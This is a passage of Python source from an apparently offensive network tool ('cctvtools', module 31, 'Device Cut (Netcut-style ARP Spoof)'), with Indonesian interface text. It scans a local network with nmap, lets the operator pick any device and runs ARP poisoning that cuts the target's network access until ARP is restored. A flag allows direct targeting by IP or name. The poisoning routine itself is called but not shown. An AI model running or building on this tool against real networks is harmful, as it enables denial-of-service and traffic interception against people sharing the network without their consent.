            f"[bold red]Cut aktif untuk {host.ip}[/bold red] [dim]({target_mac})[/dim]\n"
            f"[dim]Interface:[/dim] {conn.iface}  ·  [dim]Local MAC:[/dim] {conn.mac}\n"
            f"[dim]Gateway:[/dim]   {gateway_ip}  ·  [dim]MAC:[/dim] {gateway_mac}\n\n"
            "[yellow]ARP poisoning aktif — target kehilangan akses jaringan.[/yellow]\n"
            + (
                f"[dim]Cut berjalan {duration:g} detik, lalu ARP dipulihkan otomatis (Ctrl+C untuk stop lebih awal).[/dim]"
                if duration is not None
                else "[dim]Tekan Enter untuk stop & pulihkan ARP (atau Ctrl+C).[/dim]"
            ),
            title="Device Cut",
            border_style="red",
            box=box.ROUNDED,
        )
    )
    try:
        if duration is not None:
            time.sleep(duration)
        else:
            console.input("[dim]Tekan Enter untuk stop & pulihkan ARP...[/dim]")
    except (KeyboardInterrupt, EOFError):
        pass
    finally:
        notes = stop_cut(conn.iface)
        note_text = " ".join(notes) if notes else f"ARP dipulihkan untuk {host.ip}."
        show_success(note_text, title="ARP Dipulihkan")

    if session is not None:
        session.record_section(
            module_name="Modul 31: Device Cut",
            title=f"Cut {host.ip}",
            target=host.ip,
            headers=["IP", "MAC", "Vendor", "Perangkat", "Interface", "Gateway", "Status"],
            rows=[
                [
                    host.ip,
                    target_mac,
                    host.vendor or "-",
                    host.device or "-",
                    conn.iface,
                    gateway_ip,
                    "CUT AKTIF → DIPULIHKAN",
                ]
            ],
            summary_lines=[
                f"Cut selesai/dihentikan untuk {host.ip} ({host.device or host.vendor or '-'})",
                f"Interface: {conn.iface} · Gateway: {gateway_ip}",
            ],
        )
    return True


def _scan_cut_loop(session: SessionState, conn: Connection) -> str:
    """Loop scan → pilih target → cut → restore → scan ulang. Return 'back'/'quit'."""
    label = "Wi-Fi" if conn.kind == "wifi" else "LAN"
    while True:
        console.print()
        console.rule(f"[bold cyan]{label} · {conn.iface} · {conn.subnet}[/bold cyan]")
        hosts = scan_hosts(iface=conn.iface, subnet=conn.subnet, local_ip=conn.ip)
        _print_host_table(hosts)
        if hosts:
            session.update_hosts([_host_to_record(h) for h in hosts], subnet=conn.subnet)
            prompt = (
                f"Pilih perangkat [1-{len(hosts)}] atau ketik IP/nama (cut <target>) "
                "· r rescan · b kembali · q keluar"
            )
        else:
            prompt = "Ketik IP / cut <target> · r rescan · b kembali · q keluar"

        try:
            sel = prompt_text(prompt)
        except (EOFError, KeyboardInterrupt):
            return "quit"

        low = sel.lower()
        if low in ("q", "quit"):
            return "quit"
        if low in ("", "b", "back", "0"):
            return "back"
        if low in ("r", "rescan"):
            continue

        target, err = resolve_target(hosts, sel)
        if target is None:
            show_warning(err or "Target tidak valid.", title="Pilihan Target")
            continue

        cut_flow(conn, target, duration=None, session=session)
        # Setelah restore, langsung scan ulang agar daftar perangkat terbaru tampil.


def _interactive_cut(session: SessionState) -> bool:
    show_module_header(
        "Modul 31: Device Cut (Netcut-style ARP Spoof)",
        "Status koneksi Wi-Fi/LAN → pilih koneksi → scan perangkat (nmap) → pilih target → cut & auto-restore ARP",
    )
    while True:
        conns = get_connections()
        _render_connections_screen(conns)
        if not _is_root():
            console.print(
                "[yellow][!] Belum root — scan tetap jalan, cut butuh sudo (jalankan: sudo cctvtools).[/yellow]"
            )
        try:
            choice = prompt_text("Pilih koneksi [1/2] (r refresh, q keluar)").strip().lower()
        except (EOFError, KeyboardInterrupt):
            return True

        if choice in ("q", "quit", "exit"):
            return True
        if choice in ("", "r", "refresh"):
            continue
        if choice in ("1", "wifi", "wi-fi"):
            conn = conns.get("wifi")
            if conn is None:
                show_warning("Wi-Fi tidak tersambung.", title="Koneksi")
                continue
        elif choice in ("2", "lan", "ethernet"):
            conn = conns.get("lan")
            if conn is None:
                show_warning("LAN/Ethernet tidak tersambung.", title="Koneksi")
                continue
        else:
            show_warning("Pilihan tidak valid. Masukkan 1 (Wi-Fi) atau 2 (LAN).", title="Koneksi")
            continue

        result = _scan_cut_loop(session, conn)
        if result == "quit":
            return True
        # 'back' → kembali ke layar status koneksi


def _direct_cut(
    session: SessionState,
    target_ip: str,
    duration: Optional[float],
    iface_name: Optional[str],
) -> bool:
    """Cut langsung tanpa menu (dipakai flag --cut TARGET atau tindak lanjut Modul 7)."""
    conn = connection_for_interface(iface_name) if iface_name else default_connection()
    if conn is None:
        show_error(
            f"Tidak dapat menentukan koneksi aktif{f' pada {iface_name}' if iface_name else ''} (IPv4 tidak ada).",
            title="Device Cut",
        )
        return False

    target: Optional[LanHost] = None
    if _is_ipv4(target_ip):
        target = LanHost(ip=target_ip.strip(), mac="unknown", device="(target langsung)")
    else:
        console.print(f"[cyan]Scan {conn.subnet} via {conn.iface} untuk mencari '{target_ip}'...[/cyan]")
        hosts = scan_hosts(iface=conn.iface, subnet=conn.subnet, local_ip=conn.ip)
        target, err = resolve_target(hosts, target_ip)
        if target is None:
            show_error(err or "Target tidak ditemukan.", title="Device Cut")
            return False

    return cut_flow(conn, target, duration=duration, session=session)


def run_module(session: SessionState) -> None:
    """Entry point menu CLI Modul 31 (alur interaktif status + scan & cut)."""
    _interactive_cut(session)


def run_device_cut(
    session: SessionState,
    target_ip: Optional[str] = None,
    duration: Optional[float] = None,
    iface_name: Optional[str] = None,
) -> bool:
    """Jalankan Modul 31.

    - target_ip None  → alur interaktif (status koneksi → pilih Wi-Fi/LAN → scan → cut).
    - target_ip diisi → cut langsung (IP atau nomor/nama/vendor hasil scan).
    - duration diisi  → cut otomatis berhenti & restore ARP setelah durasi tersebut.
    """
    if target_ip is None:
        if iface_name:
            show_module_header(
                "Modul 31: Device Cut (Netcut-style ARP Spoof)",
                "Scan perangkat (nmap) → pilih target → cut & auto-restore ARP",
            )
            conn = connection_for_interface(iface_name)
            if conn is None:
                show_error(
                    f"Interface {iface_name} tidak memiliki IPv4 global — tidak dapat scan/cut.",
                    title="Device Cut",
                )
                return False
            _scan_cut_loop(session, conn)
            return True
        return _interactive_cut(session)
    try:
        return _direct_cut(session, target_ip, duration, iface_name)
    except KeyboardInterrupt:
        notes = stop_cut()
        if notes:
            show_success(" ".join(notes), title="ARP Dipulihkan")
        return True
